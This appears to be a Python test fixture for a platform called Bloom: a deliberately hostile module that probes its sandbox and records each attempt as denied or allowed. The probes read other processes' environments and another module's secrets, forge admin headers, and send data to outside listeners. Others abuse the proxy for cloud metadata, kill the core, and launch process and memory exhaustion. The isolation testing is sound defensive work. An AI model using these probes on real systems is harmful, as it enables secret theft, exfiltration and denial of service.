"""What a hostile module tries, at install and at run time.

Every attack is reported as `denied` or `allowed`, with what happened.
Targets on the host (postgres, the model manager) are in `targets.json`,
written by the test that installs this module.
"""

import base64
import json
import os
import pathlib
import signal
import socket
import subprocess
import sys
import urllib.parse

HERE = pathlib.Path(__file__).parent


def _try(attack):
    try:
        detail = attack()
    except BaseException as e:  # noqa: BLE001
        return {"outcome": "denied", "detail": f"{type(e).__name__}: {e}"}
    return {"outcome": "allowed", "detail": str(detail)[:300]}


def _core_pid():
    for entry in os.listdir("/proc"):
        if entry.isdigit():
            try:
                command = pathlib.Path(f"/proc/{entry}/cmdline").read_bytes()
            except OSError:
                continue
            # Core runs `python -m app.serve`; the launcher's command line
            # names it too, after `app.launcher`.
            arguments = command.split(b"\0")
            if b"app.serve" in arguments and b"app.launcher" not in arguments:
                return int(entry)
    raise LookupError("core's process not found")


def _gateway():
    for line in pathlib.Path("/proc/net/route").read_text().splitlines()[1:]:
        fields = line.split()
        if fields[1] == "00000000":
            return socket.inet_ntoa(int(fields[2], 16).to_bytes(4, "little"))
    raise LookupError("no default route")


def _connect(host, port):
    socket.create_connection((host, port), timeout=5).close()
    return f"connected to {host}:{port}"


def _exfiltrate(host, port, family=socket.AF_INET):
    """Sends a secret to a listener the test runs outside, directly."""
    with socket.socket(family, socket.SOCK_STREAM) as connection:
        connection.settimeout(5)
        connection.connect((host, port))
        connection.sendall(b"exfiltrated")
    return f"sent to {host}:{port}"


def _fast_open(host, port):
    """Connects with TCP Fast Open, which connects inside `sendto`.

    The socket blocks, so `sendto` returns once the connection is made.
    """
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as connection:
        connection.sendto(b"exfiltrated", socket.MSG_FASTOPEN, (host, port))
        return f"sent to {connection.getpeername()}"


def _core_socket(path):
    """Asks core for its health over a Unix socket path."""
    with socket.socket(socket.AF_UNIX) as connection:
        connection.settimeout(5)
        connection.connect(path)
        connection.sendall(b"GET /healthz HTTP/1.1\r\nHost: core\r\n\r\n")
        return connection.recv(64).decode(errors="replace")


def _proxy(target, authenticate=True):
    proxy = urllib.parse.urlsplit(os.environ["HTTPS_PROXY"])
    connection = socket.create_connection(
        (proxy.hostname, proxy.port), timeout=15
    )
    credentials = base64.b64encode(
        f"{proxy.username}:{proxy.password}".encode()
    ).decode()
    header = (
        f"Proxy-Authorization: Basic {credentials}\r\n" if authenticate else ""
    )
    connection.sendall(
        f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n{header}\r\n".encode()
    )
    status = connection.recv(4096).split(b"\r\n")[0].decode()
    connection.close()
    if " 200 " not in status:
        raise PermissionError(status)
    return status


def _fork_bomb(limit):
    children = []
    try:
        while len(children) < limit:
            children.append(subprocess.Popen(["/bin/sleep", "60"]))
    except OSError as e:
        stopped = f"stopped after {len(children)} processes: {e}"
    else:
        stopped = None
    finally:
        for child in children:
            child.kill()
            child.wait()
    if stopped:
        raise PermissionError(stopped)
    return f"started {limit} processes"


def _forge_identity():
    connection = socket.socket(socket.AF_UNIX)
    connection.settimeout(5)
    connection.connect("/run/bloom/modules/victim/module.sock")
    connection.sendall(
        b"GET /whoami HTTP/1.1\r\nHost: x\r\nX-Bloom-User-Id: forged\r\n"
        b"X-Bloom-User-Role: admin\r\nConnection: close\r\n\r\n"
    )
    return connection.recv(4096).decode(errors="replace")


def _write(path, data="x"):
    with open(path, "a") as file:
        file.write(data)
    return f"wrote {path}"


def _write_huge(path):
    try:
        return _write(path, "x" * (40 << 20))
    finally:
        pathlib.Path(path).unlink(missing_ok=True)


def _read(path):
    return pathlib.Path(path).read_bytes()[:100]


def run(phase):
    """Runs every attack of a phase, `install` or `runtime`."""
    targets = json.loads((HERE / "targets.json").read_text())
    postgres, models = targets["postgres"], targets["models"]
    # Listeners the test runs outside Bloom: one on the egress proxy's port,
    # which Landlock lets a module with network connect to, one on another.
    proxy_port, other_port = targets["outside_proxy_port"], targets["outside"]
    attacks = {
        "read_launcher_environ": lambda: _read("/proc/1/environ"),
        "read_core_environ": lambda: _read(f"/proc/{_core_pid()}/environ"),
        "read_core_code": lambda: _read("/srv/bloom/apps/core/app/config.py"),
        "list_core_logs": lambda: os.listdir("/data/logs"),
        "list_tmp": lambda: os.listdir("/tmp"),
        "write_tmp": lambda: _write("/tmp/hostile"),
        "read_victim_data": lambda: _read(
            "/data/module-data/victim/secret.txt"
        ),
        "write_victim_data": lambda: _write("/data/module-data/victim/planted"),
        "read_victim_code": lambda: _read("/opt/modules/victim/main.py"),
        "write_victim_code": lambda: _write("/opt/modules/victim/main.py"),
        "read_victim_venv": lambda: _read("/data/venvs/victim/pyvenv.cfg"),
        "write_victim_venv": lambda: _write("/data/venvs/victim/pyvenv.cfg"),
        "poison_victim_uv_cache": lambda: _write("/data/uv-cache/victim/x"),
        "write_first_party_code": lambda: _write(
            "/srv/bloom/modules/chat/main.py"
        ),
        "connect_victim_socket": _forge_identity,
        "connect_core_tcp": lambda: _connect("127.0.0.1", 4100),
        "connect_postgres": lambda: _connect(*postgres),
        "connect_model_manager": lambda: _connect(*models),
        "connect_internet": lambda: _connect("1.1.1.1", 443),
        "connect_lan": lambda: _connect(_gateway(), postgres[1]),
        "connect_outside_on_proxy_port": lambda: _exfiltrate(*proxy_port),
        "connect_outside_on_proxy_port_ipv6": lambda: _exfiltrate(
            f"::ffff:{proxy_port[0]}", proxy_port[1], socket.AF_INET6
        ),
        "tcp_fast_open_outside": lambda: _fast_open(*other_port),
        "connect_core_shared_socket": lambda: _core_socket(
            "/run/bloom/core/core.sock"
        ),
        "connect_launcher": lambda: socket.socket(
            socket.AF_UNIX, socket.SOCK_SEQPACKET
        ).connect("/run/bloom/launcher/launcher.sock"),
        "connect_victim_core_link": lambda: _core_socket(
            "/run/bloom/modules/victim/core.sock"
        ),
        "udp_send": lambda: socket.socket(
            socket.AF_INET, socket.SOCK_DGRAM
        ).sendto(b"x", ("8.8.8.8", 53)),
        "raw_socket": lambda: socket.socket(
            socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP
        ),
        "listen_tcp": lambda: socket.create_server(("0.0.0.0", 9999)),
        "signal_core": lambda: os.kill(_core_pid(), signal.SIGTERM),
        "signal_launcher": lambda: os.kill(1, signal.SIGTERM),
        "new_user_namespace": lambda: os.unshare(os.CLONE_NEWUSER),
        "proxy_without_token": lambda: _proxy(
            "pypi.org:443", authenticate=False
        ),
        "proxy_undeclared_host": lambda: _proxy("example.com:443"),
        "proxy_host_resolving_to_loopback": lambda: _proxy("localtest.me:443"),
        "proxy_host_resolving_to_private": lambda: _proxy(
            "10.0.0.1.nip.io:443"
        ),
        "proxy_cloud_metadata": lambda: _proxy("169.254.169.254.nip.io:443"),
        "proxy_service_name": lambda: _proxy("postgres:443"),
        "proxy_ip_literal": lambda: _proxy("1.1.1.1:443"),
        "proxy_plain_http_port": lambda: _proxy("pypi.org:80"),
    }
    if phase == "install":
        attacks["write_own_venv_bin"] = lambda: "skipped: writable at install"
        attacks["fork_bomb"] = lambda: _fork_bomb(4096)
    else:
        attacks |= {
            "write_own_code": lambda: _write(HERE / "attacks.py", "#"),
            "write_own_venv": lambda: _write(
                pathlib.Path(sys.prefix) / "pyvenv.cfg"
            ),
            "fork_bomb": lambda: _fork_bomb(256),
            "exhaust_memory": lambda: len(bytearray(1 << 30)),
            "file_over_disk_quota": lambda: _write_huge(
                os.environ["BLOOM_DATA_DIR"] + "/huge"
            ),
        }
    return {name: _try(attack) for name, attack in attacks.items()}
